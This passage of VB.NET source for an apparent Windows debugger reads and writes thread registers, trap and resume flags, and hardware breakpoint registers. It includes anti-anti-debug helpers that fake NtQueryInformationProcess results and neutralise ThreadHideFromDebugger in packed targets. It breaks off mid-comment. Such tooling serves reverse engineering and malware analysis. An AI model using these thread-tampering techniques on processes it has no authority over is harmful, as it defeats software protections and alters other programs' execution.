    ' Suspends the thread briefly, captures the full integer register state,
    ' and immediately resumes. Both processId and threadId are required so
    ' we can detect whether to use Wow64GetThreadContext for 32-bit processes.
    Public Function GetThreadRegisters(threadId As UInteger,
                                        processId As Integer,
                                        Optional debugAction As Action(Of String) = Nothing) As ThreadRegisters
        Dim result As New ThreadRegisters()
        Dim is32 As Boolean = IsRemoteProcess32Bit(processId)

        Dim hThread As IntPtr = OpenThread(
            THREAD_GET_CONTEXT Or THREAD_SUSPEND_RESUME, False, threadId)
        If hThread = IntPtr.Zero Then
            result.ErrorMessage = $"OpenThread failed (err {Marshal.GetLastWin32Error()})"
            Return result
        End If

        Try
            ' Suspend must always be paired with Resume — if anything between
            ' them throws (AllocHGlobal OOM, an unexpected marshal fault), the
            ' thread stays suspended forever.  Historically this had the
            ' ResumeThread sitting outside the buffer's Finally, and a single
            ' throw during a debugger session would deadlock threads that held
            ' critical sections.  The whole Suspend→...→Resume sequence lives
            ' inside its own Try/Finally now to guarantee cleanup.
            SuspendThread(hThread)
            Try
                ' WOW64_CONTEXT and x64 CONTEXT have DIFFERENT layouts — the
                ' ContextFlags field sits at offset 0x30 in x64 but offset 0
                ' in WOW64, and register offsets don't overlap at all.  Two
                ' independent code paths so we don't try to shoehorn the two
                ' shapes through one field-offset map (a previous version did
                ' exactly that: set CONTEXT_FULL at x64's 0x30 for a WoW64
                ' target, which Wow64GetThreadContext read as ContextFlags=0,
                ' happily returned True having populated nothing, and we then
                ' read register values from x64 offsets that were still zero
                ' — every WoW64 thread reported all-zero registers).
                If is32 Then
                    Dim rawBuf As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE + 16)
                    Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                    Try
                        For i As Integer = 0 To WOW64_CONTEXT_SIZE - 1
                            Marshal.WriteByte(aligned, i, 0)
                        Next
                        ' WOW64_CONTEXT_FULL (i386|CONTROL|INTEGER|SEGMENTS) plus
                        ' the DEBUG_REGISTERS bit so DR0-DR7 are populated —
                        ' without it every DR* would read back zero.
                        Marshal.WriteInt32(aligned, WOW64_CTX_FLAGS_OFF,
                                            CInt(WOW64_CONTEXT_FULL_WITH_DEBUG))
                        If Wow64GetThreadContext(hThread, aligned) Then
                            ' WOW64_CONTEXT offsets from winnt.h: Edi 0x9C,
                            ' Esi 0xA0, Ebx 0xA4, Edx 0xA8, Ecx 0xAC, Eax 0xB0,
                            ' Ebp 0xB4, Eip 0xB8, SegCs 0xBC, EFlags 0xC0,
                            ' Esp 0xC4.  Map the 32-bit values onto the 64-bit
                            ' fields so callers get a consistent view without
                            ' arch-specific unpacking — the register panel
                            ' will just display the high 32 bits as zero.
                            ' R8-R15 stay 0 (they don't exist on i386).
                            result.Rip = CULng(Marshal.ReadInt32(aligned, &HB8) And &HFFFFFFFFL)
                            result.Rsp = CULng(Marshal.ReadInt32(aligned, &HC4) And &HFFFFFFFFL)
                            result.Rbp = CULng(Marshal.ReadInt32(aligned, &HB4) And &HFFFFFFFFL)
                            result.Rax = CULng(Marshal.ReadInt32(aligned, &HB0) And &HFFFFFFFFL)
                            result.Rcx = CULng(Marshal.ReadInt32(aligned, &HAC) And &HFFFFFFFFL)
                            result.Rdx = CULng(Marshal.ReadInt32(aligned, &HA8) And &HFFFFFFFFL)
                            result.Rbx = CULng(Marshal.ReadInt32(aligned, &HA4) And &HFFFFFFFFL)
                            result.Rsi = CULng(Marshal.ReadInt32(aligned, &HA0) And &HFFFFFFFFL)
                            result.Rdi = CULng(Marshal.ReadInt32(aligned, &H9C) And &HFFFFFFFFL)
                            result.EFlags = CUInt(Marshal.ReadInt32(aligned, &HC0) And &HFFFFFFFFL)
                            result.SegCs = CUShort(Marshal.ReadInt16(aligned, &HBC) And &HFFFF)
                            ' WOW64 segment regs are stored as 32-bit DWORDs
                            ' (unlike x64 which uses WORDs), but only the low
                            ' 16 bits are meaningful; truncate for a uniform
                            ' UShort-typed field.
                            result.SegDs = CUShort(Marshal.ReadInt32(aligned, WOW64_CTX_SEGDS_OFF) And &HFFFF)
                            result.SegEs = CUShort(Marshal.ReadInt32(aligned, WOW64_CTX_SEGES_OFF) And &HFFFF)
                            result.SegFs = CUShort(Marshal.ReadInt32(aligned, WOW64_CTX_SEGFS_OFF) And &HFFFF)
                            result.SegGs = CUShort(Marshal.ReadInt32(aligned, WOW64_CTX_SEGGS_OFF) And &HFFFF)
                            result.SegSs = CUShort(Marshal.ReadInt32(aligned, WOW64_CTX_SEGSS_OFF) And &HFFFF)
                            ' DR* on i386 are 32-bit; widen into ULong for uniform display.
                            result.Dr0 = CULng(Marshal.ReadInt32(aligned, WOW64_CTX_DR0_OFF) And &HFFFFFFFFL)
                            result.Dr1 = CULng(Marshal.ReadInt32(aligned, WOW64_CTX_DR1_OFF) And &HFFFFFFFFL)
                            result.Dr2 = CULng(Marshal.ReadInt32(aligned, WOW64_CTX_DR2_OFF) And &HFFFFFFFFL)
                            result.Dr3 = CULng(Marshal.ReadInt32(aligned, WOW64_CTX_DR3_OFF) And &HFFFFFFFFL)
                            result.Dr6 = CULng(Marshal.ReadInt32(aligned, WOW64_CTX_DR6_OFF) And &HFFFFFFFFL)
                            result.Dr7 = CULng(Marshal.ReadInt32(aligned, WOW64_CTX_DR7_OFF) And &HFFFFFFFFL)
                        Else
                            result.ErrorMessage = $"Wow64GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                        End If
                    Finally
                        Marshal.FreeHGlobal(rawBuf)
                    End Try
                Else
                    Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                    Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                    Try
                        For i As Integer = 0 To CONTEXT64_SIZE - 1
                            Marshal.WriteByte(aligned, i, 0)
                        Next
                        Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_FULL_WITH_DEBUG))
                        If GetThreadContext(hThread, aligned) Then
                            result.Rip = ReadU64Bits(aligned, CTX_RIP_OFF)
                            result.Rsp = ReadU64Bits(aligned, CTX_RSP_OFF)
                            result.Rax = ReadU64Bits(aligned, CTX_RAX_OFF)
                            result.Rcx = ReadU64Bits(aligned, CTX_RCX_OFF)
                            result.Rdx = ReadU64Bits(aligned, CTX_RDX_OFF)
                            result.Rbx = ReadU64Bits(aligned, CTX_RBX_OFF)
                            result.Rbp = ReadU64Bits(aligned, CTX_RBP_OFF)
                            result.Rsi = ReadU64Bits(aligned, CTX_RSI_OFF)
                            result.Rdi = ReadU64Bits(aligned, CTX_RDI_OFF)
                            result.R8 = ReadU64Bits(aligned, CTX_R8_OFF)
                            result.R9 = ReadU64Bits(aligned, CTX_R9_OFF)
                            result.R10 = ReadU64Bits(aligned, CTX_R10_OFF)
                            result.R11 = ReadU64Bits(aligned, CTX_R11_OFF)
                            result.R12 = ReadU64Bits(aligned, CTX_R12_OFF)
                            result.R13 = ReadU64Bits(aligned, CTX_R13_OFF)
                            result.R14 = ReadU64Bits(aligned, CTX_R14_OFF)
                            result.R15 = ReadU64Bits(aligned, CTX_R15_OFF)
                            result.EFlags = ReadU32Bits(aligned, CTX_EFLAGS_OFF)
                            result.SegCs = ReadU16Bits(aligned, CTX_SEGCS_OFF)
                            result.SegDs = ReadU16Bits(aligned, CTX_SEGDS_OFF)
                            result.SegEs = ReadU16Bits(aligned, CTX_SEGES_OFF)
                            result.SegFs = ReadU16Bits(aligned, CTX_SEGFS_OFF)
                            result.SegGs = ReadU16Bits(aligned, CTX_SEGGS_OFF)
                            result.SegSs = ReadU16Bits(aligned, CTX_SEGSS_OFF)
                            result.Dr0 = ReadU64Bits(aligned, CTX_DR0_OFF)
                            result.Dr1 = ReadU64Bits(aligned, CTX_DR1_OFF)
                            result.Dr2 = ReadU64Bits(aligned, CTX_DR2_OFF)
                            result.Dr3 = ReadU64Bits(aligned, CTX_DR3_OFF)
                            result.Dr6 = ReadU64Bits(aligned, CTX_DR6_OFF)
                            result.Dr7 = ReadU64Bits(aligned, CTX_DR7_OFF)
                        Else
                            result.ErrorMessage = $"GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                        End If
                    Finally
                        Marshal.FreeHGlobal(rawBuf)
                    End Try
                End If
            Finally
                ResumeThread(hThread)
            End Try
            Return result
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    ' Sets EFlags/RFlags bit 8 (TF, trap flag) on the given thread.  After
    ' the debugger resumes the thread via ContinueDebugEvent, the CPU will
    ' execute exactly one instruction and then raise EXCEPTION_SINGLE_STEP,
    ' which the debug loop catches to implement step-into.  On WoW64 targets
    ' the flag lives in the 32-bit CONTEXT block reached via Wow64Get/Set.
    ' Returns "" on success or an error string suitable for logging.
    ' Rewrites RDX (x64) on the given thread.  x64-only — the WoW64 stdcall
    ' equivalent passes the class arg on the stack ([esp+8]), so 32-bit
    ' callers should patch memory instead.  Used by the AntiAntiDebug
    ' NtSetInformationThread hook to swap ThreadHideFromDebugger (0x11) for
    ' ThreadBasicInformation (0x00) before the syscall actually runs, so a
    ' packer trying to go dark to the debugger silently no-ops.
    Public Function SetThreadRdx(threadId As UInteger, processId As Integer, value As ULong) As String
        If IsRemoteProcess32Bit(processId) Then Return "SetThreadRdx: not supported on WoW64 targets"
        Dim hThread As IntPtr = OpenThread(
            THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT, False, threadId)
        If hThread = IntPtr.Zero Then Return $"OpenThread failed (err {Marshal.GetLastWin32Error()})"
        Try
            Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
            Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
            Try
                For i As Integer = 0 To CONTEXT64_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                ' CONTEXT_INTEGER is enough — we only touch RDX, not control regs
                ' or segments.  Reading with FULL / writing with INTEGER also
                ' works, but INTEGER-only skips FP save/restore for a small win.
                Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(&H100002UI))
                If Not GetThreadContext(hThread, aligned) Then Return $"GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Marshal.WriteInt64(aligned, CTX_RDX_OFF, CLng(value))
                If Not SetThreadContext(hThread, aligned) Then Return $"SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
            Finally
                Marshal.FreeHGlobal(rawBuf)
            End Try
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    ' Bulk write of RIP / RSP / RAX (or EIP / ESP / EAX on WoW64) on the
    ' given thread — three values in one Get/Set round-trip.  Used by the
    ' AntiAntiDebug syscall-bypass path: rewrite RIP to the caller's return
    ' address, pop the syscall's frame from RSP, and stuff a fake NTSTATUS
    ' into RAX, all in one shot so the target's very next instruction runs
    ' back in the caller with the answer we wanted, without ever entering
    ' the kernel side of NtQueryInformationProcess.  Both native x64 and
    ' WoW64 supported; on WoW64 the high 32 bits of each ULong are ignored
    ' (the CPU only sees EIP/ESP/EAX).  Returns "" on success.
    Public Function SetThreadRipRspRax(threadId As UInteger, processId As Integer,
                                        rip As ULong, rsp As ULong, rax As ULong) As String
        Dim is32 As Boolean = IsRemoteProcess32Bit(processId)
        Dim hThread As IntPtr = OpenThread(
            THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT, False, threadId)
        If hThread = IntPtr.Zero Then Return $"OpenThread failed (err {Marshal.GetLastWin32Error()})"
        Try
            If is32 Then
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To WOW64_CONTEXT_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, WOW64_CTX_FLAGS_OFF, CInt(WOW64_CONTEXT_FULL))
                    If Not Wow64GetThreadContext(hThread, aligned) Then Return $"Wow64GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Marshal.WriteInt32(aligned, WOW64_CTX_EIP_OFF, CInt(rip And &HFFFFFFFFUL))
                    Marshal.WriteInt32(aligned, WOW64_CTX_ESP_OFF, CInt(rsp And &HFFFFFFFFUL))
                    Marshal.WriteInt32(aligned, WOW64_CTX_EAX_OFF, CInt(rax And &HFFFFFFFFUL))
                    If Not Wow64SetThreadContext(hThread, aligned) Then Return $"Wow64SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            Else
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To CONTEXT64_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    ' CONTEXT_INTEGER (0x100002) | CONTEXT_CONTROL (0x100001)
                    ' = 0x100003.  Enough to read/write RIP, RSP, RAX without
                    ' paying for FP/XSAVE state on every hit.
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(&H100003UI))
                    If Not GetThreadContext(hThread, aligned) Then Return $"GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Marshal.WriteInt64(aligned, CTX_RIP_OFF, CLng(rip))
                    Marshal.WriteInt64(aligned, CTX_RSP_OFF, CLng(rsp))
                    Marshal.WriteInt64(aligned, CTX_RAX_OFF, CLng(rax))
                    If Not SetThreadContext(hThread, aligned) Then Return $"SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            End If
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    Public Function SetThreadTrapFlag(threadId As UInteger, processId As Integer) As String
        Dim is32 As Boolean = IsRemoteProcess32Bit(processId)
        Dim hThread As IntPtr = OpenThread(
            THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT, False, threadId)
        If hThread = IntPtr.Zero Then Return $"OpenThread failed (err {Marshal.GetLastWin32Error()})"

        Try
            If is32 Then
                ' WOW64_CONTEXT: EFlags at fixed offset within the 32-bit
                ' CONTEXT.  Kept aligned to 16 for safety even though the
                ' 32-bit struct only requires 4.
                Const WOW64_CTX_EFLAGS_OFF As Integer = &HC0
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To WOW64_CONTEXT_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, 0, CInt(WOW64_CONTEXT_FULL))
                    If Not Wow64GetThreadContext(hThread, aligned) Then Return $"Wow64GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Dim flags As Integer = Marshal.ReadInt32(aligned, WOW64_CTX_EFLAGS_OFF)
                    Marshal.WriteInt32(aligned, WOW64_CTX_EFLAGS_OFF, flags Or &H100)
                    If Not Wow64SetThreadContext(hThread, aligned) Then Return $"Wow64SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            Else
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To CONTEXT64_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_FULL))
                    If Not GetThreadContext(hThread, aligned) Then Return $"GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Dim flags As Integer = Marshal.ReadInt32(aligned, CTX_EFLAGS_OFF)
                    Marshal.WriteInt32(aligned, CTX_EFLAGS_OFF, flags Or &H100)
                    If Not SetThreadContext(hThread, aligned) Then Return $"SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            End If
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    ' Writes DR0-DR3 (per-address hw breakpoint slots) and DR7 (enable +
    ' RW/LEN config) on the given thread.  Caller has already encoded DR7 —
    ' see HardwareBreakpointManager.  All four slot values are always written
    ' so the caller doesn't have to read-modify-write for the ones it isn't
    ' changing; a zero DR0-DR3 with matching L0-L3=0 in DR7 disables the slot.
    ' Uses CONTEXT_DEBUG_REGISTERS (=0x100010 on x64, 0x10010 on i386) — GetContext
    ' with just that flag still returns the full sub-struct but skips filling
    ' the integer regs, which is what we want.  On WoW64 the DR registers live
    ' in the 32-bit CONTEXT via Wow64Get/SetThreadContext; the x64 CONTEXT for
    ' a WoW64 thread has its own DRs but the CPU actually enforces the 32-bit
    ' side's, so writing there would be a no-op.  Returns "" on success.
    Public Function SetThreadDebugRegisters(threadId As UInteger, processId As Integer,
                                             dr0 As ULong, dr1 As ULong, dr2 As ULong, dr3 As ULong,
                                             dr7 As ULong) As String
        Dim is32 As Boolean = IsRemoteProcess32Bit(processId)
        Dim hThread As IntPtr = OpenThread(THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT, False, threadId)
        If hThread = IntPtr.Zero Then Return $"OpenThread({threadId}) failed (err {Marshal.GetLastWin32Error()})"

        Try
            If is32 Then
                ' WOW64_CONTEXT: DR0 at 0x4, DR1 0x8, DR2 0xC, DR3 0x10, DR6 0x14, DR7 0x18
                Const WOW64_CTX_DR0_OFF As Integer = &H4
                Const WOW64_CTX_DR1_OFF As Integer = &H8
                Const WOW64_CTX_DR2_OFF As Integer = &HC
                Const WOW64_CTX_DR3_OFF As Integer = &H10
                Const WOW64_CTX_DR7_OFF As Integer = &H18
                Const WOW64_CONTEXT_DEBUG_REGISTERS As UInteger = &H10010UI
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To WOW64_CONTEXT_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, 0, CInt(WOW64_CONTEXT_DEBUG_REGISTERS))
                    If Not Wow64GetThreadContext(hThread, aligned) Then Return $"Wow64GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Marshal.WriteInt32(aligned, WOW64_CTX_DR0_OFF, CInt(dr0 And &HFFFFFFFFUL))
                    Marshal.WriteInt32(aligned, WOW64_CTX_DR1_OFF, CInt(dr1 And &HFFFFFFFFUL))
                    Marshal.WriteInt32(aligned, WOW64_CTX_DR2_OFF, CInt(dr2 And &HFFFFFFFFUL))
                    Marshal.WriteInt32(aligned, WOW64_CTX_DR3_OFF, CInt(dr3 And &HFFFFFFFFUL))
                    Marshal.WriteInt32(aligned, WOW64_CTX_DR7_OFF, CInt(dr7 And &HFFFFFFFFUL))
                    ' Re-assert the flag before SetContext — some kernels
                    ' clear ContextFlags after GetContext returns.
                    Marshal.WriteInt32(aligned, 0, CInt(WOW64_CONTEXT_DEBUG_REGISTERS))
                    If Not Wow64SetThreadContext(hThread, aligned) Then Return $"Wow64SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            Else
                Const CTX_DR0_OFF As Integer = &H48
                Const CTX_DR1_OFF As Integer = &H50
                Const CTX_DR2_OFF As Integer = &H58
                Const CTX_DR3_OFF As Integer = &H60
                Const CTX_DR7_OFF As Integer = &H70
                Const CONTEXT_DEBUG_REGISTERS As UInteger = &H100010UI
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To CONTEXT64_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_DEBUG_REGISTERS))
                    If Not GetThreadContext(hThread, aligned) Then Return $"GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Marshal.WriteInt64(aligned, CTX_DR0_OFF, BitConverter.ToInt64(BitConverter.GetBytes(dr0), 0))
                    Marshal.WriteInt64(aligned, CTX_DR1_OFF, BitConverter.ToInt64(BitConverter.GetBytes(dr1), 0))
                    Marshal.WriteInt64(aligned, CTX_DR2_OFF, BitConverter.ToInt64(BitConverter.GetBytes(dr2), 0))
                    Marshal.WriteInt64(aligned, CTX_DR3_OFF, BitConverter.ToInt64(BitConverter.GetBytes(dr3), 0))
                    Marshal.WriteInt64(aligned, CTX_DR7_OFF, BitConverter.ToInt64(BitConverter.GetBytes(dr7), 0))
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_DEBUG_REGISTERS))
                    If Not SetThreadContext(hThread, aligned) Then Return $"SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            End If
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    ' Reads the DR6 status register on a thread so the caller can determine
    ' which of DR0-DR3 fired (bits B0-B3) plus whether it was a hw-BP hit
    ' (any Bx set) vs a plain trap-flag / task-switch step (BS bit).  Also
    ' zeroes DR6 back to 0 after reading — DR6 is sticky, Windows does NOT
    ' auto-clear it, and a stale Bx bit on the next hit would misidentify
    ' the slot.  Returns "" on success; hitBits is 0 on failure.
    Public Function ReadAndClearDr6(threadId As UInteger, processId As Integer,
                                     ByRef dr6 As ULong) As String
        dr6 = 0UL
        Dim is32 As Boolean = IsRemoteProcess32Bit(processId)
        Dim hThread As IntPtr = OpenThread(THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT, False, threadId)
        If hThread = IntPtr.Zero Then Return $"OpenThread({threadId}) failed (err {Marshal.GetLastWin32Error()})"

        Try
            If is32 Then
                Const WOW64_CTX_DR6_OFF As Integer = &H14
                Const WOW64_CONTEXT_DEBUG_REGISTERS As UInteger = &H10010UI
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To WOW64_CONTEXT_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, 0, CInt(WOW64_CONTEXT_DEBUG_REGISTERS))
                    If Not Wow64GetThreadContext(hThread, aligned) Then Return $"Wow64GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    dr6 = CULng(Marshal.ReadInt32(aligned, WOW64_CTX_DR6_OFF) And &HFFFFFFFFL)
                    Marshal.WriteInt32(aligned, WOW64_CTX_DR6_OFF, 0)
                    Marshal.WriteInt32(aligned, 0, CInt(WOW64_CONTEXT_DEBUG_REGISTERS))
                    If Not Wow64SetThreadContext(hThread, aligned) Then Return $"Wow64SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            Else
                Const CTX_DR6_OFF As Integer = &H68
                Const CONTEXT_DEBUG_REGISTERS As UInteger = &H100010UI
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To CONTEXT64_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_DEBUG_REGISTERS))
                    If Not GetThreadContext(hThread, aligned) Then Return $"GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    dr6 = BitConverter.ToUInt64(BitConverter.GetBytes(Marshal.ReadInt64(aligned, CTX_DR6_OFF)), 0)
                    Marshal.WriteInt64(aligned, CTX_DR6_OFF, 0L)
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_DEBUG_REGISTERS))
                    If Not SetThreadContext(hThread, aligned) Then Return $"SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            End If
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    ' Sets the RF (resume flag, EFlags bit 16) on a thread.  Needed on the
    ' resume after a hw-BP execute hit: without RF, the CPU immediately
    ' re-triggers the same DR-driven fault on the very same instruction
    ' before it retires, causing an infinite loop.  RF is auto-cleared by
    ' the CPU after the next instruction retires successfully.
    Public Function SetThreadResumeFlag(threadId As UInteger, processId As Integer) As String
        Dim is32 As Boolean = IsRemoteProcess32Bit(processId)
        Dim hThread As IntPtr = OpenThread(THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT, False, threadId)
        If hThread = IntPtr.Zero Then Return $"OpenThread failed (err {Marshal.GetLastWin32Error()})"
        Try
            If is32 Then
                Const WOW64_CTX_EFLAGS_OFF As Integer = &HC0
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To WOW64_CONTEXT_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, 0, CInt(WOW64_CONTEXT_FULL))
                    If Not Wow64GetThreadContext(hThread, aligned) Then Return $"Wow64GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Dim flags As Integer = Marshal.ReadInt32(aligned, WOW64_CTX_EFLAGS_OFF)
                    Marshal.WriteInt32(aligned, WOW64_CTX_EFLAGS_OFF, flags Or &H10000)
                    If Not Wow64SetThreadContext(hThread, aligned) Then Return $"Wow64SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            Else
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To CONTEXT64_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_FULL))
                    If Not GetThreadContext(hThread, aligned) Then Return $"GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Dim flags As Integer = Marshal.ReadInt32(aligned, CTX_EFLAGS_OFF)
                    Marshal.WriteInt32(aligned, CTX_EFLAGS_OFF, flags Or &H10000)
                    If Not SetThreadContext(hThread, aligned) Then Return $"SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            End If
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    ' Adds delta to the given thread's RIP/EIP.  Used by the debugger's
    ' step-over-BP protocol: after INT3 fires, Windows has already advanced
    ' RIP past the 0xCC byte, so we roll back by -1 to point at the real
    ' instruction we're about to single-step through.  Returns "" on
    ' success or an error string suitable for logging.
    Public Function AdjustThreadRip(threadId As UInteger, processId As Integer, delta As Long) As String
        Dim is32 As Boolean = IsRemoteProcess32Bit(processId)
        Dim hThread As IntPtr = OpenThread(THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT, False, threadId)
        If hThread = IntPtr.Zero Then Return $"OpenThread failed (err {Marshal.GetLastWin32Error()})"

        Try
            If is32 Then
                Const WOW64_CTX_EIP_OFF As Integer = &HB8
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To WOW64_CONTEXT_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, 0, CInt(WOW64_CONTEXT_FULL))
                    If Not Wow64GetThreadContext(hThread, aligned) Then Return $"Wow64GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Dim eip As Integer = Marshal.ReadInt32(aligned, WOW64_CTX_EIP_OFF)
                    Marshal.WriteInt32(aligned, WOW64_CTX_EIP_OFF, CInt((CLng(eip) + delta) And &HFFFFFFFFL))
                    If Not Wow64SetThreadContext(hThread, aligned) Then Return $"Wow64SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            Else
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To CONTEXT64_SIZE - 1 : Marshal.WriteByte(aligned, i, 0) : Next
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_FULL))
                    If Not GetThreadContext(hThread, aligned) Then Return $"GetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                    Dim rip As Long = Marshal.ReadInt64(aligned, CTX_RIP_OFF)
                    Marshal.WriteInt64(aligned, CTX_RIP_OFF, rip + delta)
                    If Not SetThreadContext(hThread, aligned) Then Return $"SetThreadContext failed (err {Marshal.GetLastWin32Error()})"
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            End If
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    ' Marshal.ReadInt64 / ReadInt32 / ReadInt16 return signed integers.
    ' Casting the result to ULong/UInteger/UShort via CULng/CUInt/CUShort
    ' bounds-checks and throws OverflowException on any value whose top
    ' bit is set — which is every kernel-visible user-mode address on x64,
    ' plus every NTSTATUS error code (0x80000003 EXCEPTION_BREAKPOINT,
